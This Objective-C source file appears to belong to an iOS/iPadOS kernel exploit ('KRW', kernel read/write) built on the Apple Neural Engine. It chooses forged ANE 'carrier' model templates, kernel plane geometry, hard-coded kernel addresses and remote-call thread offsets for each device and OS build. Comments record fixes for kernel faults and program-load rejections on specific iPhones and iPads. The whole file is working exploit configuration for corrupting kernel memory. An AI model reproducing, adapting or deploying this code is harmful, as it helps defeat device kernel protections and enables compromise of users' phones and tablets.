#import "target.h"
#import "build_alias.h"

#import <dlfcn.h>
#import <objc/message.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>

typedef struct {
    const char *name;
    size_t size;
    const char *sha256;
} KRWTemplate;

static const KRWTemplate kReadGeneric = {
    "read_template", 65536,
    "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
};
static const KRWTemplate kReadH12 = {
    "read_h12_template", 65536,
    "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
};
static const KRWTemplate kReadH13 = {
    "read_h13_template", 65536,
    "729e2cea6e95b2676c1d5c30de811eebe6846a95b49421a5ca2e503ca7009802",
};
static const KRWTemplate kReadS6 = {
    "read_s6_template", 65536,
    "51f58675461f9581c129241d1a24dd031802d291e31c96b8470df7eb5407ba9a",
};
static const KRWTemplate kReadS9 = {
    "read_s9_template", 65536,
    "87ded250e2962d0ca0831c8c9eb0a189481e6522b9f509feba7fcc4625a0ad91",
};
static const KRWTemplate kWriteMaximum = {
    "write_max_template", 81920,
    "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
};
static const KRWTemplate kWriteExact = {
    "write_exact6_template", 81920,
    "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
};
static const KRWTemplate kZeroGeneric = {
    "zero_template", 65536,
    "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
};
static const KRWTemplate kZeroH12 = {
    "zero_h12_template", 65536,
    "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
};
static const KRWTemplate kZeroRedirect = {
    "zero_h18_template", 81920,
    "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
};
static const KRWTemplate kZeroS6 = {
    "zero_s6_template", 65536,
    "033b23a9b4f4d9cca3fd2621b0ffca87e0aa706f16e91f66a9d2d991206ff931",
};
static BOOL KRWTargetFail(NSString * _Nullable * _Nullable errorMessage,
                          NSString *message) {
    if (errorMessage) *errorMessage = message;
    return NO;
}

/* The iPad Air 5 M1 kernel has the T8103/H13 ANE. The old branch's read_s4
 * template has an ambiguous prefix for beta 5's HWX parser, so the new core's
 * H13 read carrier is used. The native one-map zero_s4 graph compiles and
 * runs on M1, but its forged procedure corrupts the ANE program object; after
 * a short burst of exact writes AppleH11ANEInterface faults on a freed 1024-byte
 * program object. M1 therefore uses the structurally supported two-map H18
 * zero carrier, which previously completed exact writes on this iPad without
 * an ANE fault. The geometry values remain derived from the exact kernelcache. */
static BOOL KRWIsIPadAir5M1(void) {
    char machine[32] = {0};
    char build[32] = {0};
    size_t machineSize = sizeof(machine);
    size_t buildSize = sizeof(build);
    if (sysctlbyname("hw.machine", machine, &machineSize, NULL, 0) != 0 ||
        sysctlbyname("kern.osversion", build, &buildSize, NULL, 0) != 0) {
        return NO;
    }
    return strcmp(machine, "iPad13,17") == 0 &&
        strcmp(KRWOffsetsBuild(machine, build), "24A446") == 0;
}

/* Matches device_has_mte() in Cyanide/kexploit/offsets.m. Kept local via
 * sysctlbyname so target.m stays self-contained and sysctl-mockable in host
 * tests. M1 iPads and other non-MTE 42-bit kernels must not set kernelUsesMTE:
 * bits 59:56 are PAC/sign bits on them, and re-merging them into a canonical
 * 0xfffffe... pointer builds a non-canonical 0xfXfffe... address that faults
 * socket preflight (Revealer-team/Terminus PR #65, verified on iPad13,4). */
static BOOL KRWTargetHardwareMTE(void) {
    char machine[64] = {0};
    size_t sz = sizeof(machine);
    if (sysctlbyname("hw.machine", machine, &sz, NULL, 0) != 0) return NO;
    if (strncmp(machine, "iPhone", 6) == 0) return atoi(machine + 6) >= 18;
    if (strncmp(machine, "iPad", 4) == 0) {
        if (atoi(machine + 4) >= 17) return YES;
        return strcmp(machine, "iPad14,3") == 0 ||
               strcmp(machine, "iPad14,4") == 0 ||
               strcmp(machine, "iPad14,5") == 0 ||
               strcmp(machine, "iPad14,6") == 0;
    }
    return NO;
}

/* iPad Pro 13-inch (M5), iPad17,3 on iPadOS 27.0 beta 4 (24A5390f).
 * The two-map zero_h18 carrier is rejected at program load (ANE code 6,
 * 0x10004) on this beta build, like the hybrid-geometry beta in Terminus
 * PR #63. Use the generic one-map zero carrier and accept a completed load. */
static BOOL KRWIsIPad17_3Beta(void) {
    char machine[32] = {0};
    char build[32] = {0};
    size_t machineSize = sizeof(machine);
    size_t buildSize = sizeof(build);
    if (sysctlbyname("hw.machine", machine, &machineSize, NULL, 0) != 0 ||
        sysctlbyname("kern.osversion", build, &buildSize, NULL, 0) != 0) {
        return NO;
    }
    return strcmp(machine, "iPad17,3") == 0 &&
        strcmp(build, "24A5390f") == 0;
}

static void KRWUseTemplates(KRWTarget *target,
                            const KRWTemplate *read,
                            const KRWTemplate *zero) {
    target->readTemplate = read->name;
    target->readTemplateSize = read->size;
    target->readTemplateSHA256 = read->sha256;
    target->writeTemplate = kWriteMaximum.name;
    target->writeTemplateSize = kWriteMaximum.size;
    target->writeTemplateSHA256 = kWriteMaximum.sha256;
    target->exactWriteTemplate = kWriteExact.name;
    target->exactWriteTemplateSize = kWriteExact.size;
    target->exactWriteTemplateSHA256 = kWriteExact.sha256;
    target->zeroTemplate = zero->name;
    target->zeroTemplateSize = zero->size;
    target->zeroTemplateSHA256 = zero->sha256;
}

static BOOL KRWSubtypeMatchesInterface(uint32_t subtype,
                                       uint32_t generation) {
    if (generation == KRWANEGenerationH11) {
        return subtype >= 3 && subtype <= 6;
    }
    if (generation == KRWANEGenerationH16) {
        return subtype == 7 || subtype == 9 || subtype == 10 ||
            subtype == 11;
    }
    return NO;
}

BOOL KRWReadANECPUSubtype(
    uint32_t *subtype,
    NSString * _Nullable * _Nullable errorMessage) {
    if (subtype) *subtype = 0;
    if (!subtype) {
        return KRWTargetFail(errorMessage, @"missing ANE subtype output");
    }
    void *framework = dlopen(
        "/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine",
        RTLD_NOW | RTLD_LOCAL);
    Class deviceInfo = NSClassFromString(@"_ANEDeviceInfo");
    SEL selector = NSSelectorFromString(@"aneSubType");
    if (!framework || !deviceInfo ||
        ![(id)deviceInfo respondsToSelector:selector]) {
        return KRWTargetFail(errorMessage,
            @"the ANE device information service is unavailable");
    }
    id value = ((id (*)(id, SEL))objc_msgSend)((id)deviceInfo, selector);
    if ([value isKindOfClass:NSNumber.class] &&
        [value unsignedLongLongValue] <= UINT32_MAX) {
        *subtype = [value unsignedIntValue];
        return YES;
    }
    NSString *architecture = [[value description] lowercaseString];
    if ([architecture isEqualToString:@"h12"]) *subtype = 3;
    else if ([architecture isEqualToString:@"h13"]) *subtype = 4;
    else if ([architecture isEqualToString:@"h14"]) *subtype = 5;
    else if ([architecture isEqualToString:@"h15"]) *subtype = 6;
    else if ([architecture isEqualToString:@"h16"]) *subtype = 7;
    else if ([architecture isEqualToString:@"h17"]) *subtype = 9;
    else if ([architecture isEqualToString:@"h18"]) *subtype = 10;
    else if ([architecture isEqualToString:@"h18g"] ||
             [architecture isEqualToString:@"h19"]) *subtype = 11;
    if (*subtype) return YES;
    return KRWTargetFail(errorMessage, [NSString stringWithFormat:
        @"the ANE device architecture is unsupported: %@",
        architecture ?: @"missing"]);
}

BOOL KRWTargetConfigure(const KRWKernelLayout *layout,
                        uint32_t hwxCPUSubtype,
                        KRWTarget *target,
                        NSString * _Nullable * _Nullable errorMessage) {
    if (target) memset(target, 0, sizeof(*target));
    if (!layout || !target) {
        return KRWTargetFail(errorMessage,
            @"missing kernel layout or target output");
    }

    char validation[160] = {0};
    if (krw_kernel_layout_validate(layout, validation,
                                   sizeof(validation)) != 0) {
        return KRWTargetFail(errorMessage,
            [NSString stringWithFormat:@"invalid derived kernel layout: %s",
                validation]);
    }
    if (!KRWSubtypeMatchesInterface(hwxCPUSubtype,
                                    layout->aneGeneration)) {
        return KRWTargetFail(errorMessage,
            [NSString stringWithFormat:
                @"ANE subtype %u does not match interface generation %u",
                hwxCPUSubtype, layout->aneGeneration]);
    }

    const BOOL legacyGeometry =
        layout->readPostObjectLinkOffset == 0 &&
        layout->readSinkLowPlane == 235 &&
        layout->writeLowPlane == 91;
    const BOOL redirectGeometry =
        layout->readPostObjectLinkOffset != 0 &&
        layout->readSinkLowPlane == 237 &&
        layout->writeLowPlane == 93;
    // Hybrid geometry pairs the legacy read sink planes with the redirect
    // write planes and link (seen on 27.0 beta kernels, e.g. 24A5355q and
    // 24A5370h). The generic one-map zero plan was verified for subtype 10/11
    // on iPhone18,3 / 24A5370h (Revealer-team/Terminus PR #63). Subtype 5 is
    // the same beta hybrid geometry on iPhone14,x / 24A5355q (#334); it uses
    // that plan as a candidate until A15 testers confirm it.
    const BOOL hybridGeometry =
        layout->readPostObjectLinkOffset != 0 &&
        layout->readSinkLowPlane == 235 &&
        layout->writeLowPlane == 93 &&
        (hwxCPUSubtype == 5 || hwxCPUSubtype == 10 || hwxCPUSubtype == 11);
    const BOOL m1IPad = KRWIsIPadAir5M1();
    if (!legacyGeometry && !redirectGeometry && !hybridGeometry) {
        return KRWTargetFail(errorMessage,
            @"the derived ANE carrier geometry has no supported model plan");
    }
    if (m1IPad && !redirectGeometry) {
        return KRWTargetFail(errorMessage,
            @"iPad Air 5 M1 carrier geometry is not the expected redirect layout");
    }

    KRWTarget configured = {0};
    configured.hwxCPUSubtype = hwxCPUSubtype;
    configured.readPostObjectLinkOffset =
        layout->readPostObjectLinkOffset;
    configured.readSinkLowPlane = layout->readSinkLowPlane;
    configured.readSinkHighPlane = layout->readSinkHighPlane;
    configured.writeLowPlane = layout->writeLowPlane;
    configured.writeHighPlane = layout->writeHighPlane;
    const uint64_t addressPrefix = layout->staticKernelBase >> 40;
    configured.socketCompatible =
        (addressPrefix == 0xffffff || addressPrefix == 0xfffffe) &&
        layout->socketPIDHashDescriptor &&
        layout->socketApertureCountPointer &&
        layout->socketApertureTablePointer && layout->socketDebug;

    // The live ANE service supplies the subtype. The exact kernelcache
    // supplies the plane geometry. Together they select one sealed carrier
    // set; an absent switch result stops before any model reaches ANE.
    const KRWTemplate *read = &kReadGeneric;
    const KRWTemplate *zero = &kZeroGeneric;
    switch (hwxCPUSubtype) {
        case 3:
            if (legacyGeometry) {
                configured.readCarrierKind = KRWReadCarrierNative;
                configured.transientZeroWrite = YES;
                configured.zeroMapCount = 1;
                configured.cloneArchitecture = "h12";
                read = &kReadH12;
                zero = &kZeroH12;
            } else if (redirectGeometry) {
                // A13 redirect geometry: the native H12 read model is baked
                // for 235/236, so use the generic read graph. The H12 one-map
                // zero graph, max-write completion acceptance and the shifted
                // exact-caller plane are the carrier set validated on the
                // same-build A13 redirect profile.
                configured.transientZeroWrite = YES;
                configured.zeroMapCount = 1;
                zero = &kZeroH12;
                configured.cloneArchitecture = "h12";
                configured.writeMaxCompletes = YES;
            }
            break;
        case 4:
            if (m1IPad) {
                configured.readCarrierKind = KRWReadCarrierNative;
                configured.transientZeroWrite = YES;
                configured.zeroMapCount = 2;
                configured.cloneArchitecture = "h13";
                configured.cloneOnDirectFailure = YES;
                configured.cloneUsesLegacyMPSDialect = YES;
                configured.traceCarrierLifetime = YES;
                read = &kReadH13;
                zero = &kZeroRedirect;
                break;
            }
            // Later H13 drivers use the legacy stack planes. The generic
            // read graph supports both geometries; the native H13 graph has
            // only the redirect-plane maps.
            configured.transientZeroWrite = YES;
            configured.zeroMapCount = 2;
            zero = &kZeroRedirect;
            if (redirectGeometry) {
                configured.readCarrierKind = KRWReadCarrierNative;
                configured.cloneArchitecture = "h13";
                read = &kReadH13;
            } else {
                // A14 legacy on 24B119 / 24B156 refuses direct H13 program
                // loads with ANE code 57 (#154, #303, #374, #316, #91, #219).
                // Try direct first so working legacy builds are unchanged;
                // transport.m engages the clone on a loaded=0, handle=0
                // refusal and retries the failed model through it.
                configured.cloneArchitecture = "h13";
                configured.cloneOnDirectFailure = YES;
            }
            break;
        case 5:
            if (hybridGeometry) {
                // Beta hybrid on A15: mirror the generic one-map zero carrier
                // that reaches READY on subtype 10/11 with the same geometry.
                // Candidate for 24A5355q (#334); not yet device-confirmed.
                configured.transientZeroWrite = YES;
                configured.zeroMapCount = 1;
                configured.acceptsCompletedLoad = YES;
                zero = &kZeroGeneric;
                break;
            }
            configured.transientZeroWrite = redirectGeometry;
            configured.zeroMapCount = 2;
            zero = &kZeroRedirect;
            break;
        case 6:
            configured.transientZeroWrite = YES;
            configured.zeroMapCount = 1;
            if (redirectGeometry) {
                read = &kReadS6;
                zero = &kZeroS6;
            }
            break;
        case 7:
            configured.transientZeroWrite = redirectGeometry;
            configured.acceptsCompletedLoad = redirectGeometry;
            configured.zeroMapCount = redirectGeometry ? 2 : 1;
            zero = redirectGeometry ? &kZeroRedirect : &kZeroGeneric;
            break;
        case 9:
            // iPhone 16 family. The two-map zero graph works with both
            // geometries: 27.0.1 has the redirect planes, 27.2 and 27.2.1 the
            // legacy ones. The native one-map graph never stored a zero on
            // the legacy planes. The two-map plan for them was validated on
            // iPhone17,3 / 24B156 by dr1408 (upstream PR #156).
            configured.transientZeroWrite = YES;
            read = &kReadS9;
            if (KRWIsIPad17_3Beta()) {
                // The two-map zero_h18 carrier is rejected at program load
                // (ANE code 6, 0x10004) on this 27.0 beta build. Use the
                // generic one-map zero carrier and accept a completed load.
                configured.zeroMapCount = 1;
                configured.acceptsCompletedLoad = YES;
                zero = &kZeroGeneric;
            } else {
                configured.zeroMapCount = 2;
                zero = &kZeroRedirect;
            }
            break;
        case 10:
        case 11:
            if (hybridGeometry) {
                // The two-map zero_h18 carrier is rejected at program load
                // (ANE code 6) with hybrid geometry, so use the generic
                // one-map zero carrier and accept a completed load as well
                // as the post-store reject (Terminus PR #63).
                configured.transientZeroWrite = YES;
                configured.zeroMapCount = 1;
                configured.acceptsCompletedLoad = YES;
                zero = &kZeroGeneric;
                break;
            }
            configured.transientZeroWrite = redirectGeometry;
            configured.zeroMapCount = redirectGeometry ? 2 : 1;
            zero = redirectGeometry ? &kZeroRedirect : &kZeroGeneric;
            break;
        default:
            break;
    }
    if (configured.zeroMapCount == 0) {
        return KRWTargetFail(errorMessage,
            [NSString stringWithFormat:
                @"ANE subtype %u has no confirmed plan for %@ geometry",
                hwxCPUSubtype,
                redirectGeometry ? @"redirect" :
                hybridGeometry ? @"hybrid" : @"legacy"]);
    }
    // iOS 27.0 beta 4 (24A5390f) rejects the two-map zero_h18 carrier at
    // program load (ANE code 6, 0x10004) across devices, not only iPad17,3
    // (PR #357 iPad17,3; issue #371 iPhone14,6; issue #409 iPhone17,1).
    // Switch any remaining two-map zero plan on this exact build to the
    // generic one-map zero carrier and accept completed loads.
    if (configured.zeroMapCount == 2) {
        char osBuild[32] = {0};
        size_t osBuildSize = sizeof(osBuild);
        if (sysctlbyname("kern.osversion", osBuild, &osBuildSize, NULL, 0) == 0 &&
            strcmp(osBuild, "24A5390f") == 0) {
            configured.zeroMapCount = 1;
            configured.acceptsCompletedLoad = YES;
            zero = &kZeroGeneric;
        }
    }
    // Legacy subtype 5 keeps the two-map zero carrier but saves the exact
    // caller procedure at plane 165. Other two-map callers use plane 163.
    configured.exactCallerProcedureLowPlane =
        configured.zeroMapCount == 2 &&
        !(hwxCPUSubtype == 5 && legacyGeometry) ? 163 : 165;
    // The redirected A13 consumer has shifted read-pair slots; its exact
    // carrier reloads the caller procedure from plane 163, not 165.
    if (hwxCPUSubtype == 3 && redirectGeometry) {
        configured.exactCallerProcedureLowPlane = 163;
    }
    KRWUseTemplates(&configured, read, zero);

    configured.staticKernelBase = layout->staticKernelBase;
    configured.imageSize = layout->imageSize;
    configured.traceRingBase = layout->traceRingBase;
    configured.traceRingCounter = layout->traceRingCounter;
    configured.scratchBase = layout->scratchBase;
    configured.scratchSize = layout->scratchSize;
    configured.hostVMInfo64ControlBase = layout->hostVMInfo64ControlBase;
    configured.hostVMInfo64DataBase = layout->hostVMInfo64DataBase;
    configured.hostVMInfo64Size = (size_t)layout->hostVMInfo64Size;
    configured.socketPIDHashDescriptor = layout->socketPIDHashDescriptor;
    configured.socketApertureCountPointer =
        layout->socketApertureCountPointer;
    configured.socketApertureTablePointer =
        layout->socketApertureTablePointer;
    configured.socketDebug = layout->socketDebug;
    configured.ipDefaultTTL = layout->ipDefaultTTL;
    configured.ip6DefaultHopLimit = layout->ip6DefaultHopLimit;
    configured.remoteCallTROLockReturn = layout->remoteCallTROLockReturn;
    configured.remoteCallTROSpillFromFP =
        layout->remoteCallTROSpillFromFP;
    configured.remoteCallThreadMutexOffset =
        layout->remoteCallThreadMutexOffset;
    configured.remoteCallThreadCtidOffset =
        layout->remoteCallThreadCtidOffset;
    configured.remoteCallThreadIPCActiveOffset =
        layout->remoteCallThreadIPCActiveOffset;
    configured.remoteCallThreadASTOffset =
        layout->remoteCallThreadASTOffset;
    configured.remoteCallTaskExcGuardOffset =
        layout->remoteCallTaskExcGuardOffset;
    configured.remoteCallExceptionActionSize =
        layout->remoteCallExceptionActionSize;
    configured.bulkReadControlBase = layout->bulkReadControlBase;
    configured.bulkReadDataBase = layout->bulkReadDataBase;
    configured.bulkReadFlavor = 3;
    configured.bulkReadCount = 4;
    configured.bulkReadAckControlBase = layout->bulkReadAckControlBase;
    configured.bulkReadAckDataBase = layout->bulkReadAckDataBase;
    configured.bulkReadAckFlavor = 5;
    configured.bulkReadAckCount = 12;
    configured.kernelUsesMTE = KRWTargetHardwareMTE();
    if (m1IPad) {
        // Loader-zeroed M1 scratch window used by the two-map H18 zero graph.
        configured.scratchBase = 0xfffffe000b6e3b40ULL;
        configured.scratchSize = 0x3000;
    }
    *target = configured;
    return YES;
}
